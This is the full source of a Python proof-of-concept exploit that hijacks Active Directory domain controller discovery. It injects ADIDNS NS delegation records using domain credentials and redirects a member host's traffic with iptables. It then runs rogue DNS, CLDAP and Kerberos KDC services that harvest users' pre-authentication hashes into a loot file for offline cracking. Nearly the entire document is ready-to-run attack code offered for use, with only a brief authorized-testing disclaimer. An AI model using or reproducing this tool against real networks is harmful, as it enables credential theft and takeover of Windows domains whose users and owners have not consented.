#!/usr/bin/env python3
"""
msdcs_hijack_poc.py — Full ADIDNS NS delegation DC locator hijack PoC.

Single-command exploit: injects ADIDNS records, sets up iptables forwarding,
runs rogue NS (53) + CLDAP (389) + KDC (88), harvests Kerberos credentials.

Usage (full auto):

    sudo python3 msdcs_hijack_poc.py \
        --domain cve.local --attacker-ip 192.168.15.238 \
        --real-dc 192.168.15.252 --member-ip 192.168.15.253 \
        --user 'cve.local/bob.marley:P@ssw0rd!' \
        --inject --iptables --proxy --out loot.krb5pa

Cleanup on exit (Ctrl+C) removes iptables rules. Use --cleanup to also
remove the injected ADIDNS records.

For authorized security testing only.
"""
import argparse
import atexit
import datetime
import os
import select
import socket
import struct
import subprocess
import sys
import threading
import uuid

# ═══════════════════════════════════════════════════════════════════════════════
# ADIDNS INJECTION — inject NS delegation + glue records
# ═══════════════════════════════════════════════════════════════════════════════

def adidns_inject(dc_ip, domain, user_string, attacker_ip, forest=None, remove=False):
    """Inject (or remove) the three ADIDNS records needed for the attack."""
    sys.path.insert(0, "/usr/share/krbrelayx")
    try:
        from dnstool import (
            DNS_COUNT_NAME, DNS_RPC_RECORD_A, DNS_RPC_RECORD_NODE_NAME,
            new_record, get_next_serial,
        )
        from ldap3 import Server, Connection, NTLM, ALL, MODIFY_ADD
    except ImportError as e:
        ts_print(f"[!] Missing dependency for ADIDNS injection: {e}")
        ts_print("    Install krbrelayx to /usr/share/krbrelayx and ldap3")
        return False

    if forest is None:
        forest = domain

    dom, rest = user_string.split("/", 1)
    user, pwd = rest.split(":", 1)
    domain_dn = "DC=" + ",DC=".join(domain.split("."))

    try:
        server = Server(dc_ip, get_info=ALL)
        conn = Connection(server, user=f"{dom}\\{user}", password=pwd,
                          authentication=NTLM, auto_bind=True)
    except Exception as e:
        ts_print(f"[!] LDAP bind failed: {e}")
        return False

    ts_print(f"[+] LDAP bound as {dom}\\{user}")

    def encode_count_name(fqdn):
        fqdn = fqdn.rstrip(".")
        labels = fqdn.split(".")
        raw = b"".join(bytes([len(l)]) + l.encode() for l in labels) + b"\x00"
        cn = DNS_COUNT_NAME()
        cn["Length"] = len(raw)
        cn["LabelCount"] = len(labels)
        cn["RawName"] = raw
        return cn

    def build_a_record(ip, serial):
        nr = new_record(1, serial)
        rd = DNS_RPC_RECORD_A()
        rd.fromCanonical(ip)
        nr["Data"] = rd.getData()
        return nr

    def build_ns_record(target_fqdn, serial):
        nr = new_record(2, serial)
        rd = DNS_RPC_RECORD_NODE_NAME()
        rd["nameNode"] = encode_count_name(target_fqdn)
        nr["Data"] = rd.getData()
        return nr

    msdcs_zone = f"_msdcs.{forest}"
    msdcs_zdn = f"DC={msdcs_zone},CN=MicrosoftDNS,DC=ForestDnsZones,{domain_dn}"
    domain_zdn = f"DC={domain},CN=MicrosoftDNS,DC=DomainDnsZones,{domain_dn}"

    records = [
        ("ns1", msdcs_zdn, msdcs_zone, "A", attacker_ip,
         lambda s: build_a_record(attacker_ip, s)),
        ("dc", msdcs_zdn, msdcs_zone, "NS", f"ns1.{msdcs_zone}",
         lambda s: build_ns_record(f"ns1.{msdcs_zone}", s)),
        ("rogue", domain_zdn, domain, "A", attacker_ip,
         lambda s: build_a_record(attacker_ip, s)),
    ]

    success = True
    for label, zdn, zone, rtype, data, builder in records:
        node_dn = f"DC={label},{zdn}"
        if remove:
            ok = conn.delete(node_dn)
            status = "OK" if ok else conn.result["description"]
            ts_print(f"[{'+'if ok else '!'}] remove {rtype} {label}.{zone}: {status}")
            continue
        try:
            serial = get_next_serial(dc_ip, dc_ip, zone, False)
        except Exception:
            serial = 1
        blob = builder(serial).getData()
        exists = conn.search(node_dn, "(objectClass=dnsNode)", attributes=["dnsRecord"])
        if exists:
            conn.modify(node_dn, {"dnsRecord": [(MODIFY_ADD, [blob])]})
            desc = conn.result["description"]
            if "success" in desc.lower() or "entryAlreadyExists" in desc:
                ts_print(f"[+] {rtype} {label}.{zone} -> {data} (appended)")
            else:
                ts_print(f"[!] {rtype} {label}.{zone}: {desc}")
                success = False
        else:
            ok = conn.add(node_dn, ["top", "dnsNode"],
                          {"dnsRecord": [blob], "dNSTombstoned": False})
            desc = conn.result["description"]
            if ok:
                ts_print(f"[+] {rtype} {label}.{zone} -> {data} (created)")
            elif "entryAlreadyExists" in desc:
                ts_print(f"[*] {rtype} {label}.{zone} -> already exists")
            else:
                ts_print(f"[!] {rtype} {label}.{zone}: {desc}")
                success = False

    conn.unbind()
    return success


# ═══════════════════════════════════════════════════════════════════════════════
# IPTABLES — forward all member traffic except KDC/CLDAP to real DC
# ═══════════════════════════════════════════════════════════════════════════════

_iptables_installed = False


def iptables_setup(member_ip, real_dc_ip):
    """Set up iptables DNAT: forward all member traffic to real DC except port 88 and UDP 389."""
    global _iptables_installed
    cmds = [
        ["sysctl", "-w", "net.ipv4.ip_forward=1"],
        # Keep KDC (88) on rogue
        ["iptables", "-t", "nat", "-A", "PREROUTING", "-p", "tcp",
         "-s", member_ip, "--dport", "88", "-j", "ACCEPT"],
        ["iptables", "-t", "nat", "-A", "PREROUTING", "-p", "udp",
         "-s", member_ip, "--dport", "88", "-j", "ACCEPT"],
        # Keep CLDAP (UDP 389) on rogue
        ["iptables", "-t", "nat", "-A", "PREROUTING", "-p", "udp",
         "-s", member_ip, "--dport", "389", "-j", "ACCEPT"],
        # Forward everything else to real DC
        ["iptables", "-t", "nat", "-A", "PREROUTING", "-p", "tcp",
         "-s", member_ip, "-j", "DNAT", "--to-destination", real_dc_ip],
        ["iptables", "-t", "nat", "-A", "PREROUTING", "-p", "udp",
         "-s", member_ip, "-j", "DNAT", "--to-destination", real_dc_ip],
        ["iptables", "-t", "nat", "-A", "POSTROUTING", "-j", "MASQUERADE"],
    ]
    for cmd in cmds:
        r = subprocess.run(cmd, capture_output=True, text=True)
        if r.returncode != 0 and "sysctl" not in cmd[0]:
            ts_print(f"[!] iptables failed: {' '.join(cmd)}: {r.stderr.strip()}")
            return False
    _iptables_installed = True
    ts_print(f"[+] iptables: forwarding {member_ip} -> {real_dc_ip} (except KDC/CLDAP)")
    return True


def iptables_cleanup(member_ip, real_dc_ip):
    """Remove the iptables rules we added."""
    cmds = [
        ["iptables", "-t", "nat", "-D", "PREROUTING", "-p", "tcp",
         "-s", member_ip, "--dport", "88", "-j", "ACCEPT"],
        ["iptables", "-t", "nat", "-D", "PREROUTING", "-p", "udp",
         "-s", member_ip, "--dport", "88", "-j", "ACCEPT"],
        ["iptables", "-t", "nat", "-D", "PREROUTING", "-p", "udp",
         "-s", member_ip, "--dport", "389", "-j", "ACCEPT"],
        ["iptables", "-t", "nat", "-D", "PREROUTING", "-p", "tcp",
         "-s", member_ip, "-j", "DNAT", "--to-destination", real_dc_ip],
        ["iptables", "-t", "nat", "-D", "PREROUTING", "-p", "udp",
         "-s", member_ip, "-j", "DNAT", "--to-destination", real_dc_ip],
        ["iptables", "-t", "nat", "-D", "POSTROUTING", "-j", "MASQUERADE"],
    ]
    for cmd in cmds:
        subprocess.run(cmd, capture_output=True)
    ts_print("[*] iptables rules removed")


# ═══════════════════════════════════════════════════════════════════════════════
# ROGUE NS — Authoritative DNS with SRV support (port 53/UDP)
# ═══════════════════════════════════════════════════════════════════════════════

DNS_TYPE = {"A": 1, "NS": 2, "CNAME": 5, "SOA": 6, "SRV": 33, "AAAA": 28, "ANY": 255}
DNS_TYPE_NAME = {v: k for k, v in DNS_TYPE.items()}


def dns_parse_qname(data, off):
    labels, jumps, return_off = [], 0, None
    while off < len(data):
        ln = data[off]
        if ln == 0:
            off += 1
            break
        if ln & 0xC0 == 0xC0:
            if return_off is None:
                return_off = off + 2
            off = struct.unpack(">H", data[off:off + 2])[0] & 0x3FFF
            jumps += 1
            if jumps > 20:
                break
            continue
        labels.append(data[off + 1:off + 1 + ln].decode("latin1"))
        off += ln + 1
    return ".".join(labels), (return_off or off)


def dns_encode_name(name):
    raw = b""
    for p in name.rstrip(".").split("."):
        raw += bytes([len(p)]) + p.encode()
    return raw + b"\x00"


def dns_rr_a(name_ptr, ip, ttl=60):
    return (name_ptr + struct.pack(">HH", 1, 1) + struct.pack(">I", ttl) +
            struct.pack(">H", 4) + socket.inet_aton(ip))


def dns_rr_srv(name_ptr, priority, weight, port, target, ttl=60):
    t = dns_encode_name(target)
    return (name_ptr + struct.pack(">HH", 33, 1) + struct.pack(">I", ttl) +
            struct.pack(">H", 6 + len(t)) + struct.pack(">HHH", priority, weight, port) + t)


def dns_build_response(tid, question, answers, additionals=None):
    an = len(answers)
    ar = len(additionals) if additionals else 0
    hdr = tid + struct.pack(">HHHHH", 0x8400, 1, an, 0, ar)
    body = question
    for rr in answers:
        body += rr
    for rr in (additionals or []):
        body += rr
    return hdr + body


def run_rogue_ns(attacker_ip, srv_target, kdc_port=88, ldap_port=389):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", 53))
    ts_print("[NS]  listening on 0.0.0.0:53/udp")
    while True:
        try:
            data, addr = s.recvfrom(4096)
        except OSError:
            break
        if len(data) < 12:
            continue
        tid = data[:2]
        qname, qend = dns_parse_qname(data, 12)
        if qend + 4 > len(data):
            continue
        qtype = struct.unpack(">H", data[qend:qend + 2])[0]
        question = data[12:qend + 4]
        qname_lower = qname.lower()
        tstr = DNS_TYPE_NAME.get(qtype, f"type-{qtype}")
        name_ptr = b"\xC0\x0C"
        if qtype == DNS_TYPE["SRV"]:
            port = kdc_port
            if "_ldap" in qname_lower:
                port = ldap_port
            elif "_kpasswd" in qname_lower:
                port = 464
            elif "_gc" in qname_lower:
                port = 3268
            answers = [dns_rr_srv(name_ptr, 0, 100, port, srv_target)]
            adds = [dns_rr_a(dns_encode_name(srv_target), attacker_ip)]
            resp = dns_build_response(tid, question, answers, adds)
            ts_print(f"[NS]  {addr[0]:<16} {tstr:<5} {qname} -> SRV {port} {srv_target}")
        elif qtype == DNS_TYPE["A"]:
            resp = dns_build_response(tid, question, [dns_rr_a(name_ptr, attacker_ip)])
            ts_print(f"[NS]  {addr[0]:<16} A     {qname} -> {attacker_ip}")
        elif qtype == DNS_TYPE["AAAA"]:
            resp = dns_build_response(tid, question, [])
        else:
            resp = dns_build_response(tid, question, [])
            ts_print(f"[NS]  {addr[0]:<16} {tstr:<5} {qname} -> empty")
        s.sendto(resp, addr)


# ═══════════════════════════════════════════════════════════════════════════════
# ROGUE CLDAP — DC locator netlogon ping responder (UDP 389)
# ═══════════════════════════════════════════════════════════════════════════════

DEFAULT_DC_FLAGS = 0x0003F3FD


def ber_decode_length(data, offset):
    if offset >= len(data):
        return 0, offset
    b = data[offset]
    if b < 0x80:
        return b, offset + 1
    n = b & 0x7F
    if offset + 1 + n > len(data):
        return 0, len(data)
    return int.from_bytes(data[offset + 1:offset + 1 + n], "big"), offset + 1 + n


def ber_decode_tlv(data, offset):
    if offset >= len(data):
        return 0, b"", offset
    tag = data[offset]
    length, off = ber_decode_length(data, offset + 1)
    end = min(off + length, len(data))
    return tag, data[off:end], end


def ber_encode_tlv(tag, value):
    if tag & 0x20:
        return bytes([tag, 0x84]) + struct.pack(">I", len(value)) + value
    n = len(value)
    if n < 0x80:
        return bytes([tag, n]) + value
    if n < 0x100:
        return bytes([tag, 0x81, n]) + value
    return bytes([tag, 0x82, n >> 8, n & 0xFF]) + value


def ber_encode_integer(val):
    if val == 0:
        return ber_encode_tlv(0x02, b"\x00")
    raw = []
    v = val
    while v > 0:
        raw.insert(0, v & 0xFF)
        v >>= 8
    if raw[0] & 0x80:
        raw.insert(0, 0)
    return ber_encode_tlv(0x02, bytes(raw))


def ber_encode_enum(val):
    return ber_encode_tlv(0x0A, bytes([val]))


def ber_encode_octetstring(val):
    if isinstance(val, str):
        val = val.encode()
    return ber_encode_tlv(0x04, val)


def parse_ldap_search(data):
    tag, seq_val, _ = ber_decode_tlv(data, 0)
    if tag != 0x30:
        return None
    off = 0
    tag, msg_id_bytes, off = ber_decode_tlv(seq_val, off)
    if tag != 0x02:
        return None
    msg_id = int.from_bytes(msg_id_bytes, "big")
    tag, search_body, off = ber_decode_tlv(seq_val, off)
    if tag != 0x63:
        return None
    soff = 0
    for _ in range(6):
        _, _, soff = ber_decode_tlv(search_body, soff)
    ftag, fval, soff = ber_decode_tlv(search_body, soff)
    result = {"msg_id": msg_id, "dns_domain": None, "host": None, "nt_ver": None}
    _parse_filter(ftag, fval, result)
    return result


def _parse_filter(tag, data, out):
    if tag == 0xA0:
        off = 0
        while off < len(data):
            ctag, cval, off = ber_decode_tlv(data, off)
            _parse_filter(ctag, cval, out)
    elif tag == 0xA3:
        off = 0
        _, attr_name, off = ber_decode_tlv(data, off)
        _, attr_val, off = ber_decode_tlv(data, off)
        key = attr_name.decode("utf-8", errors="replace").lower()
        if key == "dnsdomain":
            out["dns_domain"] = attr_val.decode("utf-8", errors="replace")
        elif key == "host":
            out["host"] = attr_val.decode("utf-8", errors="replace")
        elif key == "ntver" and len(attr_val) >= 4:
            out["nt_ver"] = struct.unpack("<I", attr_val[:4])[0]


def encode_dns_name(name, buf_offset, name_offsets):
    if not name:
        return b"\x00"
    labels = name.split(".")
    result = b""
    for i in range(len(labels)):
        suffix = ".".join(labels[i:]).lower()
        if suffix in name_offsets:
            result += struct.pack(">H", 0xC000 | name_offsets[suffix])
            return result
        name_offsets[suffix] = buf_offset + len(result)
        raw = labels[i].encode("utf-8")
        result += bytes([len(raw)]) + raw
    result += b"\x00"
    return result


def build_netlogon_response_ex(domain, forest, dc_fqdn, nb_domain, nb_computer,
                                domain_guid_bytes, site, flags=DEFAULT_DC_FLAGS):
    buf = struct.pack("<HHI", 23, 0, flags) + domain_guid_bytes
    name_offsets = {}
    off = 24
    for name in [forest, domain, dc_fqdn]:
        enc = encode_dns_name(name, off, name_offsets)
        buf += enc
        off += len(enc)
    for name in [nb_domain, nb_computer]:
        enc = encode_dns_name(name, off, name_offsets)
        buf += enc
        off += len(enc)
    buf += b"\x00"
    off += 1
    for name in [site, site]:
        enc = encode_dns_name(name, off, name_offsets)
        buf += enc
        off += len(enc)
    buf += struct.pack("<I", 0x00000005)
    buf += struct.pack("<HH", 0xFFFF, 0xFFFF)
    return buf


def build_search_result_entry(msg_id, netlogon_blob):
    obj = ber_encode_octetstring(b"")
    at = ber_encode_octetstring(b"Netlogon")
    av = ber_encode_tlv(0x31, ber_encode_octetstring(netlogon_blob))
    pa = ber_encode_tlv(0x30, at + av)
    al = ber_encode_tlv(0x30, pa)
    entry = ber_encode_tlv(0x64, obj + al)
    return ber_encode_tlv(0x30, ber_encode_integer(msg_id) + entry)


def build_search_result_done(msg_id):
    done = ber_encode_tlv(0x65, ber_encode_enum(0) +
                          ber_encode_octetstring(b"") + ber_encode_octetstring(b""))
    return ber_encode_tlv(0x30, ber_encode_integer(msg_id) + done)


def fetch_domain_guid(dc_ip, domain, user_string):
    try:
        from ldap3 import Server, Connection, NTLM, ALL
    except ImportError:
        ts_print("[CLDAP] ldap3 not installed — cannot fetch GUID")
        return None
    dom, rest = user_string.split("/", 1)
    user, pwd = rest.split(":", 1)
    dn = "DC=" + ",DC=".join(domain.split("."))
    try:
        s = Server(dc_ip, get_info=ALL)
        c = Connection(s, user=f"{dom}\\{user}", password=pwd,
                       authentication=NTLM, auto_bind=True)
        c.search(dn, "(objectClass=domain)", attributes=["objectGUID"], search_scope="BASE")
        if c.entries:
            g = str(c.entries[0].objectGUID)
            c.unbind()
            return g
        c.unbind()
    except Exception as e:
        ts_print(f"[CLDAP] GUID fetch failed: {e}")
    return None


def run_rogue_cldap(domain, forest, dc_fqdn, nb_domain, nb_computer,
                     guid_bytes, site):
    netlogon = build_netlogon_response_ex(
        domain=domain, forest=forest, dc_fqdn=dc_fqdn,
        nb_domain=nb_domain, nb_computer=nb_computer,
        domain_guid_bytes=guid_bytes, site=site)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(("0.0.0.0", 389))
    ts_print(f"[CLDAP] listening on 0.0.0.0:389/udp  dc={dc_fqdn}  flags=0x{DEFAULT_DC_FLAGS:08X}")
    while True:
        try:
            data, addr = sock.recvfrom(4096)
        except OSError:
            break
        req = parse_ldap_search(data)
        if req is None:
            continue
        msg_id = req["msg_id"]
        dns_domain = req.get("dns_domain") or "?"
        host = req.get("host") or "?"
        nt_ver = req.get("nt_ver") or 0
        ts_print(f"[CLDAP] {addr[0]:<16} ping: DnsDomain={dns_domain} "
                 f"Host={host} NtVer=0x{nt_ver:08X}")
        response = build_search_result_entry(msg_id, netlogon) + build_search_result_done(msg_id)
        sock.sendto(response, addr)


# ═══════════════════════════════════════════════════════════════════════════════
# ROGUE KDC — AS-REQ harvester with optional proxy (port 88)
# ═══════════════════════════════════════════════════════════════════════════════

KRB_ERR_PREAUTH_REQUIRED = 25
KRB_ERR_PREAUTH_FAILED = 24
HASHCAT_MODE = {23: 7500, 17: 19800, 18: 19900}


def _recvn(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            break
        buf += chunk
    return buf


def forward_to_real_kdc(data, kdc_ip, via_tcp):
    if via_tcp:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((kdc_ip, 88))
        s.sendall(struct.pack(">I", len(data)) + data)
        hdr = _recvn(s, 4)
        resp = _recvn(s, struct.unpack(">I", hdr)[0]) if len(hdr) == 4 else b""
        s.close()
        return resp
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(5)
    s.sendto(data, (kdc_ip, 88))
    resp, _ = s.recvfrom(65535)
    s.close()
    return resp


def handle_asreq(data, out, srcip, proxy=None, via_tcp=False):
    from pyasn1.codec.der.decoder import decode as der_decode
    from pyasn1.codec.der.encoder import encode as der_encode
    from impacket.krb5.asn1 import (
        AS_REQ, KRB_ERROR, METHOD_DATA, PA_DATA, ETYPE_INFO2,
        ETYPE_INFO2_ENTRY, EncryptedData, seq_set_iter,
    )
    from impacket.krb5 import constants

    try:
        req = der_decode(data, asn1Spec=AS_REQ())[0]
    except Exception:
        return forward_to_real_kdc(data, proxy, via_tcp) if proxy else None

    body = req["req-body"]
    realm = str(body["realm"])
    username = "/".join(str(x) for x in body["cname"]["name-string"])
    etypes = [int(x) for x in body["etype"]]

    enc_ts = None
    if req["padata"].hasValue():
        for pa in req["padata"]:
            if int(pa["padata-type"]) == int(constants.PreAuthenticationDataTypes.PA_ENC_TIMESTAMP.value):
                enc_ts = bytes(pa["padata-value"])
                break

    if enc_ts is not None:
        enc = der_decode(enc_ts, asn1Spec=EncryptedData())[0]
        etype = int(enc["etype"])
        cipher = bytes(enc["cipher"]).hex()
        mode = HASHCAT_MODE.get(etype, "?")
        krb5pa = f"$krb5pa${etype}${username}${realm}${cipher}"
        ts_print(f"[KDC]  {srcip}  *** HARVESTED {username}@{realm} "
                 f"(etype {etype}, hashcat -m {mode}) ***")
        ts_print(f"       {krb5pa}")
        if out:
            with open(out, "a") as f:
                f.write(krb5pa + "\n")

    if proxy:
        tag = "preauth'd" if enc_ts else "no-preauth"
        ts_print(f"[KDC]  {srcip}  proxying {tag} AS-REQ {username}@{realm}")
        return forward_to_real_kdc(data, proxy, via_tcp)

    if enc_ts is None:
        ts_print(f"[KDC]  {srcip}  AS-REQ {username}@{realm} -> PREAUTH_REQUIRED")
        e = KRB_ERROR()
        e["pvno"] = 5
        e["msg-type"] = int(constants.ApplicationTagNumbers.KRB_ERROR.value)
        t = datetime.datetime.now(datetime.timezone.utc)
        e["stime"] = t.strftime("%Y%m%d%H%M%SZ")
        e["susec"] = t.microsecond
        e["error-code"] = KRB_ERR_PREAUTH_REQUIRED
        e["realm"] = realm
        e["sname"]["name-type"] = int(constants.PrincipalNameType.NT_SRV_INST.value)
        seq_set_iter(e["sname"], "name-string", ["krbtgt", realm])
        md = METHOD_DATA()
        ei2 = ETYPE_INFO2()
        entries = []
        if 23 in etypes:
            entries = [(23, None)]
        else:
            salt = realm.upper() + username
            for et in (18, 17):
                if et in etypes:
                    entries.append((et, salt))
            if not entries:
                entries.append((etypes[0], realm.upper() + username))
        for i, (et, salt) in enumerate(entries):
            ent = ETYPE_INFO2_ENTRY()
            ent["etype"] = et
            if salt is not None:
                ent["salt"] = salt
            ei2.setComponentByPosition(i, ent)
        pa = PA_DATA()
        pa["padata-type"] = int(constants.PreAuthenticationDataTypes.PA_ETYPE_INFO2.value)
        pa["padata-value"] = der_encode(ei2)
        md.setComponentByPosition(0, pa)
        pa2 = PA_DATA()
        pa2["padata-type"] = int(constants.PreAuthenticationDataTypes.PA_ENC_TIMESTAMP.value)
        pa2["padata-value"] = b""
        md.setComponentByPosition(1, pa2)
        e["e-data"] = der_encode(md)
        return der_encode(e)

    e = KRB_ERROR()
    e["pvno"] = 5
    e["msg-type"] = int(constants.ApplicationTagNumbers.KRB_ERROR.value)
    t = datetime.datetime.now(datetime.timezone.utc)
    e["stime"] = t.strftime("%Y%m%d%H%M%SZ")
    e["susec"] = t.microsecond
    e["error-code"] = KRB_ERR_PREAUTH_FAILED
    e["realm"] = realm
    e["sname"]["name-type"] = int(constants.PrincipalNameType.NT_SRV_INST.value)
    seq_set_iter(e["sname"], "name-string", ["krbtgt", realm])
    return der_encode(e)


def run_rogue_kdc(out, proxy=None):
    udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    udp.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    udp.bind(("0.0.0.0", 88))
    tcp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    tcp.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    tcp.bind(("0.0.0.0", 88))
    tcp.listen(16)
    mode = f"PROXY -> {proxy}" if proxy else "HARVEST-ONLY"
    ts_print(f"[KDC]  listening on 0.0.0.0:88 (udp+tcp), mode {mode}")
    while True:
        r, _, _ = select.select([udp, tcp], [], [], 1.0)
        for s in r:
            if s is udp:
                data, addr = udp.recvfrom(65535)
                resp = handle_asreq(data, out, addr[0], proxy=proxy)
                if resp:
                    udp.sendto(resp, addr)
            else:
                c, addr = tcp.accept()
                try:
                    hdr = c.recv(4)
                    if len(hdr) == 4:
                        ln = struct.unpack(">I", hdr)[0]
                        buf = b""
                        while len(buf) < ln:
                            chunk = c.recv(ln - len(buf))
                            if not chunk:
                                break
                            buf += chunk
                        resp = handle_asreq(buf, out, addr[0], proxy=proxy, via_tcp=True)
                        if resp:
                            c.sendall(struct.pack(">I", len(resp)) + resp)
                finally:
                    c.close()


# ═══════════════════════════════════════════════════════════════════════════════
# MAIN
# ═══════════════════════════════════════════════════════════════════════════════

def ts_print(msg):
    ts = datetime.datetime.now().strftime("%H:%M:%S.%f")[:12]
    print(f"{ts}  {msg}", flush=True)


def main():
    ap = argparse.ArgumentParser(
        description="ADIDNS NS delegation DC locator hijack — full PoC",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Full auto (inject + iptables + proxy + harvest):
  sudo python3 msdcs_hijack_poc.py --domain cve.local --attacker-ip 192.168.15.238 \\
      --real-dc 192.168.15.252 --member-ip 192.168.15.253 \\
      --user 'cve.local/bob.marley:P@ssw0rd!' \\
      --inject --iptables --proxy --out loot.krb5pa

  # Services only (records already injected, manual iptables):
  sudo python3 msdcs_hijack_poc.py --domain cve.local --attacker-ip 192.168.15.238 \\
      --real-dc 192.168.15.252 --domain-guid <GUID> --proxy --out loot.krb5pa

  # Cleanup injected records:
  python3 msdcs_hijack_poc.py --domain cve.local --real-dc 192.168.15.252 \\
      --attacker-ip 192.168.15.238 --user 'cve.local/bob.marley:P@ssw0rd!' --cleanup
""")
    ap.add_argument("--domain", required=True, help="AD domain (e.g. cve.local)")
    ap.add_argument("--attacker-ip", required=True, help="Attacker IP address")
    ap.add_argument("--real-dc", required=True, help="Real DC IP")
    ap.add_argument("--user", default=None,
                    help="Domain creds (domain/user:pass) — needed for --inject and GUID fetch")
    ap.add_argument("--domain-guid", default=None, help="Domain GUID (skips LDAP fetch)")
    ap.add_argument("--dc-name", default=None, help="Rogue DC FQDN (default: rogue.<domain>)")
    ap.add_argument("--site", default="Default-First-Site-Name")
    ap.add_argument("--member-ip", default=None,
                    help="Member IP for iptables forwarding (required with --iptables)")
    ap.add_argument("--inject", action="store_true",
                    help="Inject ADIDNS records before starting services")
    ap.add_argument("--iptables", action="store_true",
                    help="Set up iptables DNAT forwarding (requires --member-ip)")
    ap.add_argument("--proxy", action="store_true",
                    help="Proxy KDC to real DC (transparent — auth succeeds)")
    ap.add_argument("--out", default=None, help="File to append $krb5pa$ hashes")
    ap.add_argument("--cleanup", action="store_true",
                    help="Remove injected ADIDNS records and exit")
    args = ap.parse_args()

    domain = args.domain
    forest = domain
    dc_name = args.dc_name or f"rogue.{domain}"
    nb_domain = domain.split(".")[0].upper()
    nb_computer = dc_name.split(".")[0].upper()
    site = args.site
    proxy_ip = args.real_dc if args.proxy else None

    # ── Cleanup mode ──────────────────────────────────────────────────────
    if args.cleanup:
        if not args.user:
            ts_print("[!] --cleanup requires --user for LDAP authentication")
            sys.exit(1)
        ts_print("[*] Removing ADIDNS records...")
        adidns_inject(args.real_dc, domain, args.user, args.attacker_ip, remove=True)
        sys.exit(0)

    # ── Banner ────────────────────────────────────────────────────────────
    ts_print("=" * 64)
    ts_print("ADIDNS NS Delegation — DC Locator Hijack PoC")
    ts_print("=" * 64)
    ts_print(f"  domain:      {domain} ({nb_domain})")
    ts_print(f"  forest:      {forest}")
    ts_print(f"  dc-name:     {dc_name} ({nb_computer})")
    ts_print(f"  attacker:    {args.attacker_ip}")
    ts_print(f"  real DC:     {args.real_dc}")
    ts_print(f"  site:        {site}")
    ts_print(f"  KDC mode:    {'PROXY -> ' + args.real_dc if args.proxy else 'HARVEST-ONLY'}")
    ts_print(f"  output:      {args.out or '(none)'}")
    ts_print(f"  inject:      {args.inject}")
    ts_print(f"  iptables:    {args.iptables} ({args.member_ip or 'n/a'})")
    ts_print("")
    ts_print("  Chain: rogue NS (:53) -> rogue CLDAP (:389) -> rogue KDC (:88)")
    ts_print("=" * 64)

    # ── Step 1: ADIDNS injection ──────────────────────────────────────────
    if args.inject:
        if not args.user:
            ts_print("[!] --inject requires --user for LDAP authentication")
            sys.exit(1)
        ts_print("")
        ts_print("[*] Step 1: Injecting ADIDNS records...")
        ok = adidns_inject(args.real_dc, domain, args.user, args.attacker_ip)
        if not ok:
            ts_print("[!] ADIDNS injection had errors — records may already exist, continuing...")
        ts_print("")

    # ── Step 2: iptables forwarding ───────────────────────────────────────
    if args.iptables:
        if not args.member_ip:
            ts_print("[!] --iptables requires --member-ip")
            sys.exit(1)
        ts_print("[*] Step 2: Setting up iptables forwarding...")
        iptables_setup(args.member_ip, args.real_dc)
        atexit.register(iptables_cleanup, args.member_ip, args.real_dc)
        ts_print("")

    # ── Step 3: Domain GUID ───────────────────────────────────────────────
    guid_str = args.domain_guid
    if guid_str:
        ts_print(f"[+] Domain GUID (manual): {guid_str}")
    elif args.user:
        ts_print("[*] Fetching domain GUID from real DC...")
        guid_str = fetch_domain_guid(args.real_dc, domain, args.user)
        if guid_str:
            ts_print(f"[+] Domain GUID: {guid_str}")
    if not guid_str:
        guid_str = str(uuid.uuid4())
        ts_print(f"[!] Using random GUID: {guid_str} — DC locator will likely reject this")
    guid_bytes = uuid.UUID(guid_str).bytes_le

    # ── Step 4: Start rogue services ──────────────────────────────────────
    threads = [
        threading.Thread(target=run_rogue_ns, daemon=True,
                         args=(args.attacker_ip, dc_name)),
        threading.Thread(target=run_rogue_cldap, daemon=True,
                         args=(domain, forest, dc_name, nb_domain,
                               nb_computer, guid_bytes, site)),
        threading.Thread(target=run_rogue_kdc, daemon=True,
                         args=(args.out, proxy_ip)),
    ]
    for t in threads:
        t.start()

    ts_print("")
    ts_print("[*] All services running. Waiting for targets...")
    ts_print("    Trigger: reboot member, or run on member:")
    ts_print(f"      ipconfig /flushdns && nltest /dsgetdc:{domain} /force")
    ts_print("    Press Ctrl+C to stop.")
    ts_print("")

    try:
        while True:
            for t in threads:
                t.join(timeout=1.0)
    except KeyboardInterrupt:
        ts_print("")
        ts_print("[*] Shutting down.")
        if _iptables_installed:
            ts_print("[*] Cleaning up iptables rules...")


if __name__ == "__main__":
    main()
